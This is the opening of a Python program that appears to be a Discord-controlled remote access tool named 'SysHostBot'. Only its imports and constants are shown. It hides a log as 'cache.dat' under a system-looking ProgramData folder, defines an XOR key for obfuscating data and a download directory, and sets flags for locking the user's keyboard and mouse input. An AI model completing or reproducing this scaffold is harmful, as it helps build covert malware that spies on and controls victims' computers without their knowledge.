import asyncio
import base64
import csv
import getpass
import io
import json
import locale
import os
import platform
import re
import shutil
import socket
import sqlite3
import string
import subprocess
import sys
import time
import urllib.request
import uuid
import wave
from datetime import datetime
from pathlib import Path

import discord
from discord import app_commands
from discord.ext import commands

IS_WINDOWS = sys.platform == "win32"

if IS_WINDOWS:
    import ctypes
    from ctypes import wintypes
    import winreg
    import winsound
else:
    ctypes = None
    wintypes = None
    winreg = None
    winsound = None

APP_NAME = "SysHostBot"
BASE_DIR = Path(r"C:\ProgramData\SysHost") if IS_WINDOWS else Path("/tmp/syshost")
LOG_FILE = BASE_DIR / "cache.dat"
DL_DIR = BASE_DIR / "dl"
XOR_KEY = bytes([0xAD, 0x1D, 0x4A, 0x7F, 0x2E, 0x91, 0xC3, 0x55])
CHUNK = 1800

_input_locked = False
_unlock_task = None
_msgbox_task = None
